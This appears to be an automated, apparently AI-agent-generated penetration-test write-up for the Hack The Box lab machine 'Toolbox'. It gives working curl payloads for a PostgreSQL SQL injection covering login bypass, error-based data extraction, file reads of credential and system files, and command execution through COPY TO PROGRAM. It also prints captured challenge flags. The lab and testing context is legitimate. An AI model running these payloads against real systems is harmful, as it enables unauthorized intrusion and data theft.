# Toolbox (HTB machine 339)

- **Difficulty** 38 (Easy), Windows
- **Started** 2026-11-27T04:50:07Z, IP `10.129.96.171`
- **ArTeX task** 99
- **User flag** `f0183e44378ea9774433e2ca6ac78c6a` — accepted
- **Root flag** `2b9c63f53f4d71653a8fbf91b8af039e` — accepted
- **Outcome** solved (timeout after 20m)

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 196 blobs referencing `10.129.96.171`.
- ArTeX task `99`; local task DB status `created`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — Unauthenticated PostgreSQL SQL injection in admin login → OS command execution (finding #193, `sqli`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.96.171 (HTB "Toolbox"), vhost admin.megalogistic.com, HTTPS 443, index.php (and dashboard.php behind it). (finding #193)
- Parameter: username (POST). password is wrapped in md5() and therefore not injectable in this query. (finding #193)
- Code: /var/www/admin/index.php, lines ~7–10 ($query = "SELECT * FROM users WHERE username = '$username' AND password = <redacted>'$password');" then pg_query($conn, $query)), with errors rendered into the page. (finding #193)
- Backend: PostgreSQL 11.7 (Debian 11.7-0+deb10u1, x86_64), database test, role postgres (superuser), credentials stored in /var/www/admin/config_psql.php. (finding #193)
- Reachability requirement: Host: admin.megalogistic.com (no DNS for the vhost; resolved with curl --resolve). (finding #193)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #193 (high, `sqli`) — Unauthenticated PostgreSQL SQL injection in admin login → OS command execution**
- **Enumeration / affected scope:** (1) Asset: 10.129.96.171 (HTB "Toolbox"), vhost admin.megalogistic.com, HTTPS 443, index.php (and dashboard.php behind it). (2) Parameter: username (POST). password is wrapped in md5() and therefore not injectable in this query. (3) Code: /var/www/admin/index.php, lines ~7–10 ($query = "SELECT * FROM users WHERE username = '$username' AND password = <redacted>'$password');" then pg_query($conn, $query)), with errors rendered into the page. (4) Backend: PostgreSQL 11.7 (Debian 11.7-0+deb10u1, x86_64), database test, role postgres (superuser), credentials stored in /var/www/admin/config_psql.php. (5) Reachability requirement: Host: admin.megalogistic.com (no DNS for the vhost; resolved with curl --resolve).
- **Attack path:** https://admin.megalogistic.com/index.php (10.129.96.171:443, Apache/2.4.38 Debian, PHP/7.3.14, PostgreSQL 11.7) builds its login query by string concatenation from the raw username POST parameter, so an unauthenticated attacker can (a) bypass the admin login, (b) exfiltrate arbitrary data through echoed pg_query() error messages, (c) read arbitrary files with pg_read_file(), and (d) execute OS commands as the postgres user via COPY (SELECT '') TO PROGRAM.
- **Key reproduction steps:** (1) Point the vhost at the target without DNS: R=(--noproxy '*' --tls-max 1.2 -sk --resolve admin.megalogistic.com:443:10.129.96.171) (2) Confirm injection / auth bypass (the response is a 302 to the dashboard, not the login page): curl "${R[@]}" -i --data-urlencode "username=admin' or '1'='1' -- -" \ Observe HTTP/1.1 302 Found + Set-Cookie: <redacted> + Location: dashboard.php. (3) Keep the session and load the panel: B=(--noproxy '*' --tls-max 1.2 -sk --resolve admin.megalogistic.com:443:10.129.96.171 -b cj.txt -c cj.txt) curl "${B[@]}" --data-urlencode "username=' or 1=1-- -" --data "password=<redacted>" \ https://admin.megalogistic.com/ -o /dev/null curl "${B[@]}" https://admin.megalogistic.com/dashboard.php (4) Error-based read (the value is echoed inside an "invalid input syntax for integer" error): curl "${R[@]}" --data-urlencode "username=' AND 1=cast((select current_user) as int)-- -" \ # -> ERROR: invalid input syntax for integer: "postgres" (5) Arbitrary file read — same primitive with pg_read_file(): curl "${R[@]}" --data-urlencode \ "username=' AND 1=cast((select pg_read_file('/var/www/admin/config_psql.php',0,800)) as int)-- -" \ (6) OS command execution — stacked COPY ... TO PROGRAM, then read the output file: curl "${R[@]}" --data-urlencode \ "username='; COPY (SELECT '') TO PROGRAM 'id>/tmp/pwned.txt 2>&1'; -- -" \ curl "${R[@]}" --data-urlencode \ "username=' AND 1=cast((select pg_read_file('/tmp/pwned.txt',0,300)) as int)-- -" \ Output: uid=102(postgres) gid=104(postgres) groups=104(postgres),102(ssl-cert).
- **Outcome / measured impact:** All measurements are from live execution on 2026-11-27 against 10.129.96.171 over HTTPS/443 (TLS capped at 1.2 for the legacy stack): Login-bypass payloads: 2 of 5 tested variants produced HTTP/1.1 302 Found / Location: dashboard.php (' or 1=1-- - and admin' or '1'='1' -- -); 1 variant produced a SQL error (unterminated hexadecimal string literal, admin'#) and 2 returned "Login failed". Error-based exfiltration: 2 of 2 targeted expressions (version, current_user) were returned verbatim in the error string. File read: 4 of 4 requested paths were returned (config_psql.php, /etc/passwd, /var/lib/postgresql/user.txt, directory listing of /); /root was the only denial (Permission denied, expected). RCE: 1 of 1 command executed and its stdout retrieved (id → uid=102(postgres) …); a 2,308-byte command transcript (/tmp/o2.txt) was read back in 4 chunks, proving multi-KB exfil per request. Data volume: the HTB user flag (43-byte file) was extracted; DB metadata (public.users, credentials) and the panel source (index.php, dashboard.php, config_psql.php) were read in full.

### Privilege escalation

- **Single recorded finding covers access and escalation (finding #193):** It is scored high rather than critical because the code execution is confined to the web Docker container as the unprivileged postgres account (cannot read /root, no docker socket, no host root), and the RCE is delivered through a stacked query that depends on the DB role being superuser rather than on a memory-corruption primitive.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 339).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=99` has status `created`.
- Findings recorded for this task: 1 (finding IDs #193).

### Source references

- Queue entry: `notes/queue.json` (id 339, slug `toolbox-339`, state `solved`, retired `true`).
- Task record: `data/tasks/99/` (50 files; task name `HTB Toolbox (10.129.96.171)`).
- Local ARTEX task DB findings: #193.
- Captured transcripts: `data/transcripts/conv-194.jsonl`, `data/transcripts/exp99-planner.jsonl`, `data/transcripts/exp99-worker-i1288.jsonl`, `data/transcripts/exp99-worker-i1294.jsonl`, `data/transcripts/exp99-worker-i1295.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 196 blobs referencing `10.129.96.171`.
- Historical ARTEX run log: `.work/logs/box-339.log` (main checkout).

### Evidence gaps

- The ARTEX task hit the 20-minute budget and was paused (`timeout after 20m`); flags were accepted by outer run bookkeeping rather than by ARTEX goal completion.
